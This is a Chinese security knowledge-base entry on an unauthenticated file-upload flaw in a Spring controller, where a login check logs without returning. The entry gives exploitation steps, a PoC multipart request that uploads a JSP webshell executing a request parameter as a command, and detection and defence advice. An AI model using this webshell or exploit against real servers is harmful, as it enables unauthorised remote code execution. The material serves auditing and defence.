---
id: web-generic-file-upload-login-check-no-return-unauth-jsp-upload
title: areaManagementUpdate 登录校验失败只 log 无 return：未授权继续执行 uploadFile，保留原扩展名写入 Web 目录落 JSP webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: missing-return-after-login-check-unauth-file-upload
tags:
- file-upload
- auth-bypass
- missing-return
- webshell
- jsp
- spring
- unauth
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T15:33:24+08:00'
  notes: 已对照原文与图19-22核对：@RequestMapping /system/{areaId}/areaManagementUpdate（已按截图修正卡内原误写的 /area/{id}/ 前缀），tOperator==null 分支仅 log 无 return，继续执行 uploadFile；uploadFile 取 file1、保留原扩展名写 /boss/sysweb/uploadpic/bosslogo/；图21 upload.html 传 1.jsp，图22 ScentedTea Shell 可见 .jsp。原理/PoC 与原文一致，无版本/CVE，无 sources 字段，路径 web/generic/file-upload 合法，无比赛名。未验证点：未实机复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-login-check-no-return-unauth-jsp-upload/
draft: false
kb_aliases:
- 鉴权失败未 return 未授权上传
- 登录判断没 return 继续执行
- areaManagementUpdate 未授权文件上传
- 未登录上传 jsp webshell
- uploadFile 扩展名未过滤 getshell
---

## 一句话结论

Spring 控制器 `/system/{areaId}/areaManagementUpdate`（POST）：`Ioperator tOperator = (Ioperator) request.getSession().getAttribute("managerInfo"); if (tOperator == null) { this.log.info("登陆超时，重新回到登陆页面"); }` 之后既没有 `return` 也没有重定向/抛异常，代码继续执行到 `uploadFile(request, command)`；而 `uploadFile()` 从 multipart 取 `file1`，用 `原文件名.substring(lastIndexOf("."))` 保留原始扩展名拼成 `时间戳+随机3位+i+扩展名`，写入 `FileOutputStream("/boss/sysweb/uploadpic/bosslogo/" + newfileName)`（Web 可访问目录）。未登录直接 POST 上传 `1.jsp` 即可在 `/boss/sysweb/uploadpic/bosslogo/<新文件名>` 访问执行，getshell（原文用 ScentedTea Shell 连接成功）。

## 原理

- **鉴权分支缺失控制流终止**：`if (tOperator == null)` 分支只 `this.log.info("登陆超时，重新回到登陆页面")`，没有 `return;`、`response.sendRedirect(...); return;` 或抛异常，Java 方法顺序执行，未登录请求继续走到 `setDefaultValue/showInfo/uploadFile/commonService.update/addSysLog` 并返回重定向——鉴权形同虚设。
- **上传逻辑**：`uploadFile` 拼 `newfileName = DateUtil.fomatDateToString(new Date(),"yyyyMMddHHmmss") + StringUtil.getRandom(3) + i + mf.get(0).getOriginalFilename().substring(mf.get(0).getOriginalFilename().lastIndexOf("."))`——只截取原文件名的最后一个 `.` 之后部分作扩展名，**没有任何扩展名白名单/黑名单，也没有重命名为安全后缀**；随后 `FileOutputStream("/boss/sysweb/uploadpic/bosslogo/" + newfileName)` 写入并 `command.setLogourl(picpath)`。写入路径在 Web 根下，Tomcat 对 `.jsp` 会编译执行。
- **危害**：未登录任意文件上传 → JSP webshell 落盘 → 服务器 RCE。

## 触发条件

- Java/Spring MVC 应用，该更新路由的登录校验只记日志（或缺 `return`）；
- 未登录可直接访问 `/system/{areaId}/areaManagementUpdate`（`/system/{areaId}/...` 这类 REST 风格路由）且 `areaId` 参数存在即可；
- `uploadFile` 保留原始扩展名写入 Web 可访问目录，容器允许解析 JSP（Tomcat 等）；
- 上传字段名为 `file1`（代码 `request.getFiles("file1")`）。

## 利用步骤

1. 读源码或用 Burp 抓页面表单，确认上传字段 `file1` 和路由 `/system/1/areaManagementUpdate.do`（`areaId` 可用任意存在的 area id）；
2. 未登录构造 multipart 请求，`file1` 上传一个 JSP webshell（如 `1.jsp`）；
3. 服务器返回重定向 `/system/areaManagementRight.do?areaId=1&remessage=system.edit.success`，并在 `/boss/sysweb/uploadpic/bosslogo/` 生成 `yyyyMMddHHmmss + 随机3位 + 1 + .jsp`（如 `2019...31.jsp`）；
4. 根据文件名/日志（或枚举/接口回显的 logo URL）访问 `http://target/boss/sysweb/uploadpic/bosslogo/<newfileName>`，执行 webshell 连接管理（原文 ScentedTea Shell 文件列表可见 70.93KB 的 `xxx31.jsp`）。

## PoC

```http
POST /system/1/areaManagementUpdate.do HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=---------------------------WebKitFormBoundary7MA4YWxkTrZu0gW

-----------------------------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="file1"; filename="1.jsp"
Content-Type: application/octet-stream

<%@ page import="java.util.*,java.io.*"%><% if(request.getParameter("c")!=null){ Process p=Runtime.getRuntime().exec(request.getParameter("c")); ... } %>
-----------------------------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

（另：同文 `/page/pageTemplateAddFile` 也缺登录校验，见 [[web-generic-command-injection-unzip-upload-filename-dollarparen-zip]]。）

## 变体与关联

- **同类“鉴权失败分支未终止”**：[[web-generic-auth-bosscms-admin-init-header-no-exit]]（PHP header 跳转无 exit 继续执行后台方法）、[[web-generic-auth-zentao-endresponse-exception-deny-continue]]（禅道 deny 异常被捕获后继续）、[[web-golang-gin-middleware-missing-abort-authz-bypass-rce]]（Gin 中间件未 Abort）。
- **上传扩展名零校验**：[[web-generic-file-upload-extension-zero-check]]。
- 审计要点：看到 `if (!login) { log.info(...) }` 而无 `return`，即可判定后续所有逻辑未授权可达。

## 检测与防御

- 鉴权失败立即 `return`/抛异常/`response.sendRedirect` 后 return，并在拦截器层统一拦截，不依赖控制器内零散判断；
- 上传白名单扩展名（或干脆只允许图片并重编码），用随机文件名+不可解析扩展名存到 web 根之外，经下载接口鉴权读取；web 目录目录级禁执行上传目录的脚本；
- 检测：对每个 REST 路由去 Cookie/清空 session 重放测试是否仍执行敏感操作（特别是返回 302 却继续写库/写文件的）。
